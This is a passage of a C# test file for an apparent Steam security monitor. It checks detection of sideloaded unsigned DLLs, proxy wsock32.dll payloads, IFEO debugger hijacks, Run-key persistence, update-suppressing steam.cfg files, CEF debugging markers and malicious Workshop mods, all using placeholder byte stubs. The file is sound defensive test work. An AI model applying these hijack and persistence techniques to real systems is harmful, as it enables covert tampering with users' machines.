        byte[] officialMss32 = "MZ_OFFICIAL_MSS32_P4"u8.ToArray();
        byte[] officialUiJs = Encoding.UTF8.GetBytes("console.log('official steamui chunk');");
        byte[] signedThirdPartyDll = "MZ_SIGNED_VALVE_HELPER_P4"u8.ToArray();

        string steamExePath = Path.Combine(steamRoot, "steam.exe");
        string officialMss32Path = Path.Combine(binDir, "mss32.dll");
        string officialUiJsPath = Path.Combine(steamUiDir, "official.js");
        string signedDllPath = Path.Combine(win64Dir, "tier0_signed.dll");
        await File.WriteAllBytesAsync(steamExePath, officialSteamExe);

        // 生成有效的 .manifest + .installed 清单（含官方 mss32.dll 与 steamui/official.js）
        byte[] dummyZip = CreateZipBytes(("steam.exe", officialSteamExe));
        string manifest = $$"""
            "steam_client_win64"
            {
                "manifest_version"        "1"
                "steam_win64"
                {
                    "file"        "steam_win64.zip.1111"
                    "size"        "{{dummyZip.Length}}"
                    "sha2"        "{{Hashing.Sha256Bytes(dummyZip)}}"
                    "IsBootstrapperPackage"        "1"
                }
            }
            """;
        await File.WriteAllTextAsync(Path.Combine(pkgDir, "steam_client_win64.manifest"), manifest, new UTF8Encoding(false));

        string installedBodyLf =
            $"bin\\,-1;1794535550;0\n" +
            $"steamui\\,-1;1794535550;0\n" +
            $"steam.exe,{officialSteamExe.Length};1794535550;{SteamPackageArchive.ComputeCrc32(officialSteamExe)}\n" +
            $"bin\\mss32.dll,{officialMss32.Length};1794535550;{SteamPackageArchive.ComputeCrc32(officialMss32)}\n" +
            $"steamui\\official.js,{officialUiJs.Length};1794535550;{SteamPackageArchive.ComputeCrc32(officialUiJs)}\n" +
            $"OSVER=20\nVERSION=3\n";
        string installedSha1 = Convert.ToHexString(SHA1.HashData(Encoding.UTF8.GetBytes(installedBodyLf)));
        await File.WriteAllTextAsync(
            Path.Combine(pkgDir, "steam_client_win64.installed"),
            (installedBodyLf + $"SHA1={installedSha1}\n").Replace("\n", "\r\n", StringComparison.Ordinal),
            new UTF8Encoding(false));

        string runSubKey = $@"{testRegistryPrefix}\Chokepoint\Run";
        string ifeoSubKey = $@"{testRegistryPrefix}\Chokepoint\IFEO\steam.exe";
        string appExePath = Path.Combine(AppContext.BaseDirectory, "SteamSentinel.exe");

        // 预设一条基线良性 Run 项与合法 SteamSentinelTray
        using (RegistryKey hkcu = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, RegistryView.Default))
        using (RegistryKey runKey = hkcu.CreateSubKey(runSubKey, writable: true))
        {
            runKey.SetValue("BenignUpdater", "\"C:\\Program Files\\Vendor\\updater.exe\"", RegistryValueKind.String);
            if (File.Exists(appExePath))
            {
                runKey.SetValue("SteamSentinelTray", $"\"{appExePath}\" --tray", RegistryValueKind.String);
            }
        }

        DateTimeOffset fakeNow = new(2026, 12, 17, 15, 0, 0, TimeSpan.Zero);
        SignatureResult MockVerifier(string path, SafeFileHandle? _)
        {
            if (path.Equals(steamExePath, StringComparison.OrdinalIgnoreCase) ||
                path.Equals(signedDllPath, StringComparison.OrdinalIgnoreCase))
            {
                return new SignatureResult(SignatureStatus.Valid, "Trusted Valve")
                {
                    SignerSubject = "CN=Valve, O=Valve Corp., C=US",
                    IsValveSigner = true
                };
            }

            return new SignatureResult(SignatureStatus.Unsigned, "Unsigned test binary");
        }

        byte[] embeddedCore = EmbeddedCoreFixture();
        string embeddedCoreHash = Hashing.Sha256Bytes(embeddedCore);
        byte[] embeddedWsockBytes = EmbeddedHostFixture(embeddedCore);

        string portableMalwareDir = Path.Combine(workDir, "portable-malware-tray");
        Directory.CreateDirectory(portableMalwareDir);
        string portableMalwareExe = Path.Combine(portableMalwareDir, "SteamSentinel.exe");
        byte[] portableMalwareBytes = "MZ_PORTABLE_KNOWN_MALWARE_TRAY_P4"u8.ToArray();
        await File.WriteAllBytesAsync(portableMalwareExe, portableMalwareBytes);
        await WriteMinimalPortableManifestAsync(portableMalwareDir);
        string portableMalwareSha = Hashing.Sha256Bytes(portableMalwareBytes);

        RuleSet watcherRules = new()
        {
            KnownHashes =
            [
                .. baseRules.KnownHashes,
                new HashRule { Id = "STEAMALERT-CORE", Sha256 = embeddedCoreHash, Malware = true, Severity = FindingSeverity.Critical },
                new HashRule { Id = "STEAMALERT-PORTABLE-TRAY-TEST", Sha256 = portableMalwareSha, Malware = true, Severity = FindingSeverity.Critical }
            ],
            KnownDomains = [.. baseRules.KnownDomains],
            KnownProcessNames = [.. baseRules.KnownProcessNames],
            KnownRunValueNames = [.. baseRules.KnownRunValueNames],
            KnownTaskNames = [.. baseRules.KnownTaskNames],
            KnownPathTemplates = [.. baseRules.KnownPathTemplates],
            SuspiciousStrings = [.. baseRules.SuspiciousStrings],
            SteamInjectionNames = [.. baseRules.SteamInjectionNames],
            DangerousExtensions = [.. baseRules.DangerousExtensions],
            ArchiveExtensions = [.. baseRules.ArchiveExtensions]
        };

        ConcurrentQueue<GuardAlertEvent> alerts = new();
        SteamChokepointWatcherOptions options = new()
        {
            SteamRoots = [steamRoot],
            Rules = watcherRules,
            DebounceDelay = TimeSpan.FromMilliseconds(200),
            RegistryPollInterval = TimeSpan.FromMinutes(10),
            AlertCooldown = TimeSpan.FromMinutes(5),
            WatcherRebuildInitialDelay = TimeSpan.FromMilliseconds(30),
            UtcNowProvider = () => fakeNow,
            SignatureVerifier = MockVerifier,
            RunRegistryTargets = [new ChokepointRegistryTarget(RegistryHive.CurrentUser, RegistryView.Default, runSubKey, "HKCU")],
            IfeoRegistryTargets = [new ChokepointRegistryTarget(RegistryHive.CurrentUser, RegistryView.Default, ifeoSubKey, "HKLM")]
        };

        SteamChokepointWatcher watcher = new(options);
        watcher.AlertRaised += (_, evt) => alerts.Enqueue(evt);

        try
        {
            watcher.Start();
            Check("V050 SteamChokepointWatcher 启动后挂载 32 KiB 缓冲区监听且基线不误报",
                watcher.IsRunning && watcher.ActiveWatcherCount >= 4 && alerts.IsEmpty);

            // 1. 捕获 .cef-enable-remote-debugging 与异常禁更 steam.cfg
            string markerPath = Path.Combine(steamRoot, ".cef-enable-remote-debugging");
            string cfgPath = Path.Combine(steamRoot, "steam.cfg");
            await File.WriteAllBytesAsync(markerPath, []);
            await File.WriteAllTextAsync(cfgPath, "BootStrapperInhibitAll=Enable\nBootStrapperForceSelfUpdate=Disable\n", Encoding.UTF8);

            await WaitUntilAsync(() => alerts.Count >= 2, TimeSpan.FromSeconds(5));
            GuardAlertEvent[] cfgAndMarkerAlerts = alerts.ToArray();
            Check("V050 SteamChokepointWatcher 通过 FSW 防抖捕获 .cef-enable-remote-debugging 与禁更 steam.cfg",
                cfgAndMarkerAlerts.Any(a => a.Finding?.RuleId == "STEAM-DEBUG-MARKER" && a.TargetPath.Equals(markerPath, StringComparison.OrdinalIgnoreCase)) &&
                cfgAndMarkerAlerts.Any(a => a.Finding?.RuleId == "STEAM-CFG-UPDATE-SUPPRESSION-PAIR" && a.TargetPath.Equals(cfgPath, StringComparison.OrdinalIgnoreCase)));

            // 2. 捕获未清单无签名侧载 DLL 与篡改 UI 脚本
            string rogueDllPath = Path.Combine(binDir, "rogue_sideload.dll");
            string badUiPath = Path.Combine(steamUiDir, "tampered_alert.js");
            await File.WriteAllBytesAsync(rogueDllPath, "MZ_ROGUE_SIDELOAD_DLL"u8.ToArray());
            await File.WriteAllTextAsync(badUiPath, "function BMustShowSupportAlertDialog(){ return !0; }", Encoding.UTF8);

            await WaitUntilAsync(() => alerts.Count >= 4, TimeSpan.FromSeconds(5));
            GuardAlertEvent[] peAndUiAlerts = alerts.ToArray();
            Check("V050 SteamChokepointWatcher 捕获未知无签名侧载 DLL 与 SteamUI 脚本篡改",
                peAndUiAlerts.Any(a => a.Finding?.RuleId == "STEAM-UNLISTED-UNSIGNED-BINARY" && a.TargetPath.Equals(rogueDllPath, StringComparison.OrdinalIgnoreCase)) &&
                peAndUiAlerts.Any(a => a.Finding?.RuleId == "STEAM-UI-SEMANTIC-TAMPERING" && a.TargetPath.Equals(badUiPath, StringComparison.OrdinalIgnoreCase)));

            // 3. 官方清单匹配文件与合法签名 DLL 必须静默放行
            int countBeforeOfficial = alerts.Count;
            await File.WriteAllBytesAsync(officialMss32Path, officialMss32);
            await File.WriteAllBytesAsync(officialUiJsPath, officialUiJs);
            await File.WriteAllBytesAsync(signedDllPath, signedThirdPartyDll);
            await Task.Delay(450);

            Check("V050 SteamChokepointWatcher 自动静默放行官方 .installed 清单文件与可信签名二进制",
                alerts.Count == countBeforeOfficial);

            // 4. 冷却去重（5 分钟内同路径+哈希不重复告警；超过 5 分钟或内容哈希变化后允许再次告警）
            int countBeforeCooldown = alerts.Count;
            await File.WriteAllBytesAsync(rogueDllPath, "MZ_ROGUE_SIDELOAD_DLL"u8.ToArray());
            await Task.Delay(450);
            bool suppressedWithinCooldown = alerts.Count == countBeforeCooldown;

            fakeNow = fakeNow.AddMinutes(6);
            await File.WriteAllBytesAsync(rogueDllPath, "MZ_ROGUE_SIDELOAD_DLL"u8.ToArray());
            await WaitUntilAsync(() => alerts.Count > countBeforeCooldown, TimeSpan.FromSeconds(5));
            bool firedAfterCooldown = alerts.Count == countBeforeCooldown + 1;

            Check("V050 SteamChokepointWatcher 同目标 5 分钟冷却去重生效且到期后恢复告警",
                suppressedWithinCooldown && firedAfterCooldown);

            // 5. 暂停静音与恢复
            watcher.Pause(TimeSpan.FromMinutes(10));
            bool pausedStateOk = watcher.IsPaused && watcher.PausedUntilUtc == fakeNow.AddMinutes(10);
            int countWhilePaused = alerts.Count;
            string pausedDropPath = Path.Combine(binDir, "paused_rogue.dll");
            await File.WriteAllBytesAsync(pausedDropPath, "MZ_PAUSED_DROP"u8.ToArray());
            await Task.Delay(450);
            bool silentWhilePaused = alerts.Count == countWhilePaused;

            watcher.Resume();
            bool resumedStateOk = !watcher.IsPaused && watcher.PausedUntilUtc is null;
            string afterResumePath = Path.Combine(binDir, "resumed_rogue.dll");
            await File.WriteAllBytesAsync(afterResumePath, "MZ_RESUMED_DROP"u8.ToArray());
            await WaitUntilAsync(() => alerts.Count > countWhilePaused, TimeSpan.FromSeconds(5));

            Check("V050 SteamChokepointWatcher 暂停期间完全静音且恢复后立即重新监听",
                pausedStateOk && silentWhilePaused && resumedStateOk &&
                alerts.Any(a => a.TargetPath.Equals(afterResumePath, StringComparison.OrdinalIgnoreCase)));

            // 6. 注册表巡检：合法 SteamSentinelTray 跳过，新增 IFEO Debugger 与恶意 Run 项触发告警
            int countBeforeReg = alerts.Count;
            using (RegistryKey hkcu = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, RegistryView.Default))
            {
                using (RegistryKey ifeoKey = hkcu.CreateSubKey(ifeoSubKey, writable: true))
                {
                    ifeoKey.SetValue("Debugger", "\"C:\\Temp\\SteamIfeoLoader.exe\"", RegistryValueKind.String);
                }

                using (RegistryKey runKey = hkcu.CreateSubKey(runSubKey, writable: true))
                {
                    runKey.SetValue("ServiceAppMscopiAuto", "\"C:\\Users\\test\\AppData\\Local\\ServiceApp\\ServiceApp.exe\"", RegistryValueKind.String);
                    runKey.SetValue("BenignNewTool", "\"C:\\Tools\\safe-tool.exe\"", RegistryValueKind.String);
                }
            }

            await watcher.PollRegistryOnceAsync();
            GuardAlertEvent[] regAlerts = alerts.Skip(countBeforeReg).ToArray();
            await watcher.PollRegistryOnceAsync();
            bool regCooldownDedup = alerts.Count == countBeforeReg + regAlerts.Length;

            Check("V050 SteamChokepointWatcher PollRegistryOnceAsync 捕获新增 IFEO 劫持与高危 Run 项且去重",
                regAlerts.Length == 2 &&
                regAlerts.Any(a => a.Finding?.RuleId == "STEAM-IFEO-DEBUGGER-HIJACK" && a.Severity == FindingSeverity.Critical) &&
                regAlerts.Any(a => a.Finding?.RuleId == "PERSISTENCE-RUN-KNOWN") &&
                regCooldownDedup);

            // 6b. 即使 SteamSentinelTray 命中便携清单豁免，若目标 EXE 命中已知恶意哈希仍必须告警
            string isolatedExemptionRunKey = $@"{testRegistryPrefix}\Chokepoint\ExemptionRun";
            List<GuardAlertEvent> trayExemptionAlerts = [];
            using (SteamChokepointWatcher trayCheckWatcher = new(new SteamChokepointWatcherOptions
            {
                SteamRoots = [],
                Rules = watcherRules,
                RegistryPollInterval = TimeSpan.FromMinutes(10),
                AlertCooldown = TimeSpan.FromMinutes(5),
                UtcNowProvider = () => fakeNow,
                RunRegistryTargets =
                [
                    new ChokepointRegistryTarget(
                        RegistryHive.CurrentUser,
                        RegistryView.Default,
                        isolatedExemptionRunKey,
                        "HKCU",
                        LogicalKeyPathForTesting: @"Software\Microsoft\Windows\CurrentVersion\Run")
                ],
                IfeoRegistryTargets = []
            }))
            {
                trayCheckWatcher.AlertRaised += (_, evt) => trayExemptionAlerts.Add(evt);

                if (File.Exists(appExePath))
                {
                    using RegistryKey hkcu = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, RegistryView.Default);
                    using RegistryKey runKey = hkcu.CreateSubKey(isolatedExemptionRunKey, writable: true);
                    runKey.SetValue("SteamSentinelTray", $"\"{appExePath}\" --tray", RegistryValueKind.String);
                }

                await trayCheckWatcher.PollRegistryOnceAsync();
                bool cleanTraySkipped = trayExemptionAlerts.Count == 0;

                using (RegistryKey hkcu = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, RegistryView.Default))
                using (RegistryKey runKey = hkcu.CreateSubKey(isolatedExemptionRunKey, writable: true))
                {
                    runKey.SetValue("SteamSentinelTray", $"\"{portableMalwareExe}\" --tray", RegistryValueKind.String);
                }

                await trayCheckWatcher.PollRegistryOnceAsync();
                bool portableExempted = SystemScanner.IsLegitimateTrayAutoStartEntry(
                    "HKCU",
                    @"Software\Microsoft\Windows\CurrentVersion\Run",
                    "SteamSentinelTray",
                    $"\"{portableMalwareExe}\" --tray");

                Check("V050 SteamChokepointWatcher 命中便携托盘豁免路径但包含已知恶意哈希时绝不跳过告警",
                    cleanTraySkipped &&
                    portableExempted &&
                    trayExemptionAlerts.Count == 1 &&
                    trayExemptionAlerts[0].Severity == FindingSeverity.Critical &&
                    trayExemptionAlerts[0].Finding is { RuleId: "PERSISTENCE-RUN-KNOWN", IsKnownMalware: true } &&
                    string.Equals(trayExemptionAlerts[0].Finding?.Sha256, portableMalwareSha, StringComparison.OrdinalIgnoreCase));
            }

            // 6c. Millennium wsock32.dll 豁免不得屏蔽内嵌假红信载荷与重解析点 millennium 目录
            string millenniumDir = Path.Combine(steamRoot, "millennium");
            string wsockPath = Path.Combine(steamRoot, "wsock32.dll");
            Directory.CreateDirectory(millenniumDir);

            int countBeforeBenignWsock = alerts.Count;
            await File.WriteAllBytesAsync(wsockPath, "MZ_BENIGN_MILLENNIUM_WSOCK32"u8.ToArray());
            await Task.Delay(450);
            bool benignMillenniumExempted = alerts.Count == countBeforeBenignWsock;

            await File.WriteAllBytesAsync(wsockPath, embeddedWsockBytes);
            await WaitUntilAsync(() => alerts.Count > countBeforeBenignWsock, TimeSpan.FromSeconds(5));
            GuardAlertEvent[] embeddedWsockAlerts = alerts.Skip(countBeforeBenignWsock).ToArray();
            bool embeddedWsockDetected = embeddedWsockAlerts.Any(a =>
                a.TargetPath.Equals(wsockPath, StringComparison.OrdinalIgnoreCase) &&
                a.Severity == FindingSeverity.Critical &&
                a.Finding?.RuleId == SteamAlertEmbeddedEvidence.RuleId);

            File.Delete(wsockPath);
            Directory.Delete(millenniumDir, recursive: false);
            string junctionMillenniumTarget = Path.Combine(workDir, "millennium-junction-target");
            Directory.CreateDirectory(junctionMillenniumTarget);
            Directory.CreateDirectory(millenniumDir);
            V020RecoverySetJunction(millenniumDir, junctionMillenniumTarget);
            try
            {
                int countBeforeJunctionWsock = alerts.Count;
                await File.WriteAllBytesAsync(wsockPath, "MZ_JUNCTION_MILLENNIUM_WSOCK32"u8.ToArray());
                await WaitUntilAsync(() => alerts.Count > countBeforeJunctionWsock, TimeSpan.FromSeconds(5));
                GuardAlertEvent[] junctionWsockAlerts = alerts.Skip(countBeforeJunctionWsock).ToArray();
                bool junctionMillenniumRejected = junctionWsockAlerts.Any(a =>
                    a.TargetPath.Equals(wsockPath, StringComparison.OrdinalIgnoreCase) &&
                    a.Severity == FindingSeverity.High &&
                    a.Finding?.RuleId == "STEAM-PROXY-DLL-PRESENT");

                Check("V050 SteamChokepointWatcher 在 millennium 存在时仍检出内嵌载荷 wsock32.dll 且拒绝重解析点豁免",
                    benignMillenniumExempted && embeddedWsockDetected && junctionMillenniumRejected);
            }
            finally
            {
                if (File.Exists(wsockPath))
                {
                    File.Delete(wsockPath);
                }

                if (Directory.Exists(millenniumDir))
                {
                    Directory.Delete(millenniumDir, recursive: false);
                }
            }

            // 7. 异常退避重建与 Dispose 释放确认
            watcher.SimulateWatcherErrorForTesting(steamRoot);
            await WaitUntilAsync(() => watcher.IsRunning && watcher.ActiveWatcherCount >= 4, TimeSpan.FromSeconds(3));
            bool rebuiltAlive = watcher.IsRunning && watcher.ActiveWatcherCount >= 4;

            int countBeforePostRebuildDrop = alerts.Count;
            string postRebuildDllPath = Path.Combine(steamRoot, "post_rebuild_rogue.dll");
            await File.WriteAllBytesAsync(postRebuildDllPath, "MZ_POST_REBUILD"u8.ToArray());
            await WaitUntilAsync(() => alerts.Count > countBeforePostRebuildDrop, TimeSpan.FromSeconds(5));
            bool rebuiltCapturesNewEvents = alerts.Any(a => a.TargetPath.Equals(postRebuildDllPath, StringComparison.OrdinalIgnoreCase));

            watcher.Dispose();
            int countAfterDispose = alerts.Count;
            await File.WriteAllBytesAsync(Path.Combine(binDir, "after_dispose.dll"), "MZ_AFTER_DISPOSE"u8.ToArray());
            await Task.Delay(350);

            Check("V050 SteamChokepointWatcher 异常退避重建恢复监听且 Dispose 后零残留告警",
                rebuiltAlive && rebuiltCapturesNewEvents && !watcher.IsRunning && watcher.ActiveWatcherCount == 0 && alerts.Count == countAfterDispose);
        }
        finally
        {
            watcher.Dispose();
        }
    }

    private static async Task TestWorkshopIncrementalWatcherAsync(string workDir, string junctionLink)
    {
        string workshopRoot = Path.Combine(workDir, "steamapps", "workshop", "content");
        string modsRoot = Path.Combine(workDir, "game", "Mods");
        Directory.CreateDirectory(workshopRoot);
        Directory.CreateDirectory(modsRoot);

        ConcurrentQueue<string> scannedTargets = new();
        ConcurrentQueue<GuardAlertEvent> alerts = new();
        int currentConcurrent = 0;
        int maxConcurrent = 0;
        bool busyYield = false;

        async Task<ScanReport> FakeScanAsync(string targetPath, CancellationToken token)
        {
            int active = Interlocked.Increment(ref currentConcurrent);
            int snapshotMax;
            do
            {
                snapshotMax = Volatile.Read(ref maxConcurrent);
                if (active <= snapshotMax) break;
            }
            while (Interlocked.CompareExchange(ref maxConcurrent, active, snapshotMax) != snapshotMax);

            try
            {
                scannedTargets.Enqueue(targetPath);
                await Task.Delay(60, token).ConfigureAwait(false);

                ScanReport report = new()
                {
                    Mode = ScanMode.Quick,
                    CompletedAtUtc = DateTimeOffset.UtcNow
                };

                string folderName = Path.GetFileName(Path.TrimEndingDirectorySeparator(targetPath));
                if (folderName == "99990001")
                {
                    string evilDll = Path.Combine(targetPath, "evil_mod.dll");
                    report.Findings.Add(new Finding
                    {
                        RuleId = "STEAMALERT-MOD-LOADER-20261203",
                        Category = FindingCategory.File,
                        Severity = FindingSeverity.Critical,
                        Score = 100,
                        TitleText = (MessageText)"Test Malware Mod",
                        Target = evilDll,
                        Sha256 = new string('A', 64),
                        IsKnownMalware = true,
                        CanRemediate = true
                    });
                }
                else if (folderName == "LowOnlyMod")
                {
                    report.Findings.Add(new Finding
                    {
                        RuleId = "INFO-OBSERVATION",
                        Category = FindingCategory.File,
                        Severity = FindingSeverity.Medium,
                        Score = 30,
                        TitleText = (MessageText)"Benign medium note",
                        Target = targetPath,
                        IsKnownMalware = false
                    });
                }
                else if (folderName == "CoverageOnlyMod")
                {
                    report.Findings.Add(new Finding
                    {
                        RuleId = "SYSTEM-SCAN-PARTIAL",
                        Category = FindingCategory.Coverage,
                        Severity = FindingSeverity.High,
                        Score = 30,
                        TitleText = (MessageText)"Coverage note",
                        Target = targetPath,
                        IsKnownMalware = false
                    });
                }

                return report;
            }
            finally
            {
                Interlocked.Decrement(ref currentConcurrent);
            }
        }

        WorkshopIncrementalWatcherOptions options = new()
        {
            WorkshopContentRoots = [workshopRoot],
            ModRoots = [modsRoot],
            QuietStabilityPeriod = TimeSpan.FromMilliseconds(150),
            MaximumQueueSize = 64,
            BusyYieldPollInterval = TimeSpan.FromMilliseconds(50),
            ShouldYield = () => busyYield,
            ScanTargetAsync = FakeScanAsync
        };

        WorkshopIncrementalWatcher watcher = new(options);
        watcher.AlertRaised += (_, evt) => alerts.Enqueue(evt);

        try
        {
            watcher.Start();

            // 1. 忽略 .tmp / .part / downloading 临时文件及重解析点目录
            string ignoredWorkshop = Path.Combine(workshopRoot, "431960", "88880001");
            string downloadingSubdir = Path.Combine(ignoredWorkshop, "downloading");
            Directory.CreateDirectory(downloadingSubdir);
            await File.WriteAllBytesAsync(Path.Combine(ignoredWorkshop, "payload.tmp"), "TMP"u8.ToArray());
            await File.WriteAllBytesAsync(Path.Combine(ignoredWorkshop, "payload.part"), "PART"u8.ToArray());
            await File.WriteAllBytesAsync(Path.Combine(downloadingSubdir, "mod.dll"), "DL"u8.ToArray());

            string ignoredJunctionMod = Path.Combine(modsRoot, "linked-mod");
            Directory.CreateDirectory(ignoredJunctionMod);
            V020RecoverySetJunction(ignoredJunctionMod, Path.GetDirectoryName(junctionLink)!);
            try
            {
                await File.WriteAllBytesAsync(Path.Combine(ignoredJunctionMod, "inner.dll"), "JUNC"u8.ToArray());
            }
            catch
            {
            }

            await Task.Delay(350);
            Check("V050 WorkshopIncrementalWatcher 彻底忽略 .tmp/.part/downloading 临时文件与重解析点",
                scannedTargets.IsEmpty && alerts.IsEmpty);

            if (Directory.Exists(ignoredJunctionMod))
            {
                Directory.Delete(ignoredJunctionMod, recursive: false);
            }

            // 2. 按 <AppId>\<WorkshopId> 聚合防抖 + 写入静默稳定期后派发，且恶意文件绝不被删除
            string maliciousWorkshopDir = Path.Combine(workshopRoot, "294100", "99990001");
            Directory.CreateDirectory(maliciousWorkshopDir);
            string maliciousDllPath = Path.Combine(maliciousWorkshopDir, "evil_mod.dll");
            byte[] maliciousBytes = "MZ_EVIL_WORKSHOP_MOD_CONTENT"u8.ToArray();
            await File.WriteAllBytesAsync(maliciousDllPath, maliciousBytes);
            await Task.Delay(40);
            await File.WriteAllBytesAsync(Path.Combine(maliciousWorkshopDir, "About.xml"), "<ModMetaData/>"u8.ToArray());

            await WaitUntilAsync(() => alerts.Count == 1, TimeSpan.FromSeconds(5));
            await Task.Delay(250);

            int maliciousScanCount = scannedTargets.Count(p => p.Equals(maliciousWorkshopDir, StringComparison.OrdinalIgnoreCase));
            GuardAlertEvent workshopAlert = alerts.First();
            Check("V050 WorkshopIncrementalWatcher 按 AppId/WorkshopId 聚合防抖触发一次扫描并派发告警且零删除源文件",
                maliciousScanCount == 1 &&
                workshopAlert.Severity == FindingSeverity.Critical &&
                workshopAlert.TargetPath.Equals(maliciousWorkshopDir, StringComparison.OrdinalIgnoreCase) &&
                workshopAlert.Finding is { IsKnownMalware: true, RuleId: "STEAMALERT-MOD-LOADER-20261203" } &&
                workshopAlert.PartialReport is not null &&
                File.Exists(maliciousDllPath) &&
                (await File.ReadAllBytesAsync(maliciousDllPath)).SequenceEqual(maliciousBytes));

            // 3. _busy 让行与多目录严格串行扫描，且仅强证据触发告警（忽略 Medium/Coverage）
            busyYield = true;
            int scansBeforeYield = scannedTargets.Count;
            int alertsBeforeBenign = alerts.Count;

            string modA = Path.Combine(modsRoot, "LowOnlyMod");
            string modB = Path.Combine(modsRoot, "CoverageOnlyMod");
            string modC = Path.Combine(modsRoot, "CleanMod");
            Directory.CreateDirectory(modA);
            Directory.CreateDirectory(modB);
            Directory.CreateDirectory(modC);
            await File.WriteAllBytesAsync(Path.Combine(modA, "a.dll"), "A"u8.ToArray());
            await File.WriteAllBytesAsync(Path.Combine(modB, "b.dll"), "B"u8.ToArray());
            await File.WriteAllBytesAsync(Path.Combine(modC, "c.dll"), "C"u8.ToArray());

            await Task.Delay(350);
            bool yieldedWhileBusy = scannedTargets.Count == scansBeforeYield;

            busyYield = false;
            await WaitUntilAsync(() => scannedTargets.Count >= scansBeforeYield + 3, TimeSpan.FromSeconds(5));
            await Task.Delay(150);

            Check("V050 WorkshopIncrementalWatcher 遵守主窗忙碌让行、严格串行扫描且非强证据不误报",
                yieldedWhileBusy &&
                maxConcurrent == 1 &&
                alerts.Count == alertsBeforeBenign);

            // 3b. 验证文件大小持续变化时静默稳定期会等待写完再入队，以及最大 64 去重队列上限
            int scansBeforeGrowth = scannedTargets.Count;
            string growingMod = Path.Combine(modsRoot, "GrowingMod");
            Directory.CreateDirectory(growingMod);
            string growingFile = Path.Combine(growingMod, "stream.pak");
            await using (FileStream growStream = new(growingFile, FileMode.CreateNew, FileAccess.Write, FileShare.Read))
            {
                await growStream.WriteAsync("CHUNK1"u8.ToArray());
                await growStream.FlushAsync();
                await Task.Delay(250); // 已超过 150ms 稳定窗但句柄尚未关闭、大小仍在增长
                bool heldWhileLockedOrGrowing = scannedTargets.Count == scansBeforeGrowth;
                await growStream.WriteAsync("CHUNK2_MORE_BYTES"u8.ToArray());
                await growStream.FlushAsync();

                Check("V050 WorkshopIncrementalWatcher 文件仍在写入占锁或大小变化时不提前派发扫描",
                    heldWhileLockedOrGrowing);
            }

            await WaitUntilAsync(() => scannedTargets.Any(p => p.Equals(growingMod, StringComparison.OrdinalIgnoreCase)), TimeSpan.FromSeconds(5));
            Check("V050 WorkshopIncrementalWatcher 写入静默稳定后完成入队扫描并支持 BelowNormal 扫描委托构造",
                scannedTargets.Any(p => p.Equals(growingMod, StringComparison.OrdinalIgnoreCase)) &&
                WorkshopIncrementalWatcher.BuildBelowNormalWorkerDelegate(new ArchiveWorkerClient()) is not null);

            // 3c. 验证最大 64 去重队列上限（重复目标拒绝且超出 64 项不溢出）
            TaskCompletionSource<bool> firstScanStarted = new(TaskCreationOptions.RunContinuationsAsynchronously);
            TaskCompletionSource<bool> releaseGate = new(TaskCreationOptions.RunContinuationsAsynchronously);
            string queueModRoot = Path.Combine(workDir, "queue-cap-mods");
            Directory.CreateDirectory(queueModRoot);
            using (WorkshopIncrementalWatcher capWatcher = new(new WorkshopIncrementalWatcherOptions
            {
                WorkshopContentRoots = [],
                ModRoots = [queueModRoot],
                QuietStabilityPeriod = TimeSpan.FromMilliseconds(50),
                MaximumQueueSize = 64,
                ScanTargetAsync = async (_, token) =>
                {
                    firstScanStarted.TrySetResult(true);
                    await releaseGate.Task.WaitAsync(token).ConfigureAwait(false);
                    return new ScanReport { Mode = ScanMode.Quick, CompletedAtUtc = DateTimeOffset.UtcNow };
                }
            }))
            {
                capWatcher.Start();
                string blockerMod = Path.Combine(queueModRoot, "blocker");
                Directory.CreateDirectory(blockerMod);
                _ = capWatcher.TryEnqueueTarget(blockerMod);
                await firstScanStarted.Task.WaitAsync(TimeSpan.FromSeconds(3));

                int accepted = 0;
                for (int i = 0; i < 70; i++)
                {
                    string modDir = Path.Combine(queueModRoot, $"mod-{i:D2}");
                    Directory.CreateDirectory(modDir);
                    if (capWatcher.TryEnqueueTarget(modDir))
                    {
                        accepted++;
                    }
                }

                bool duplicateRejected = !capWatcher.TryEnqueueTarget(Path.Combine(queueModRoot, "mod-00"));
                int queueCount = capWatcher.PendingQueueCount;
                releaseGate.TrySetResult(true);

                Check("V050 WorkshopIncrementalWatcher 队列支持去重且严格限制最大 64 个待扫描项",
                    accepted == 64 && duplicateRejected && queueCount == 64);
            }

            // 3d. 验证回调线程零同步采样与 Error 事件后指数退避自愈重建
            string healRoot = Path.Combine(workDir, "heal-mods");
            string asyncSampleMod = Path.Combine(healRoot, "AsyncSampleMod");
            Directory.CreateDirectory(asyncSampleMod);
            await File.WriteAllBytesAsync(Path.Combine(asyncSampleMod, "payload.dll"), "MZ_ASYNC_SAMPLE"u8.ToArray());

            ConcurrentQueue<string> healScanned = new();
            using (WorkshopIncrementalWatcher healWatcher = new(new WorkshopIncrementalWatcherOptions
            {
                WorkshopContentRoots = [],
                ModRoots = [healRoot],
                QuietStabilityPeriod = TimeSpan.FromMilliseconds(120),
                WatcherRebuildInitialDelay = TimeSpan.FromMilliseconds(30),
                WatcherRebuildMaxDelay = TimeSpan.FromMilliseconds(120),
                ScanTargetAsync = (target, _) =>
                {
                    healScanned.Enqueue(target);
                    return Task.FromResult(new ScanReport { Mode = ScanMode.Quick, CompletedAtUtc = DateTimeOffset.UtcNow });
                }
            }))
            {
                healWatcher.Start();
                int initialWatchers = healWatcher.ActiveWatcherCount;
                int beforeSyncCallback = healWatcher.SnapshotCaptureCount;
                healWatcher.ProcessWatchEventForTesting(
                    healRoot,
                    isWorkshopContentRoot: false,
                    Path.Combine(asyncSampleMod, "payload.dll"));
                int immediatelyAfterCallback = healWatcher.SnapshotCaptureCount;

                await WaitUntilAsync(
                    () => healScanned.Any(p => p.Equals(asyncSampleMod, StringComparison.OrdinalIgnoreCase)),
                    TimeSpan.FromSeconds(5));
                bool asyncSampledOk =
                    immediatelyAfterCallback == beforeSyncCallback &&
                    healWatcher.SnapshotCaptureCount >= beforeSyncCallback + 2 &&
                    healScanned.Any(p => p.Equals(asyncSampleMod, StringComparison.OrdinalIgnoreCase));

                healWatcher.SimulateWatcherErrorForTesting(healRoot);
                await WaitUntilAsync(
                    () => healWatcher.IsRunning && healWatcher.ActiveWatcherCount == initialWatchers,
                    TimeSpan.FromSeconds(3));
                bool healedWatcherAlive = healWatcher.IsRunning && healWatcher.ActiveWatcherCount == initialWatchers;

                string postHealMod = Path.Combine(healRoot, "PostErrorRebuildMod");
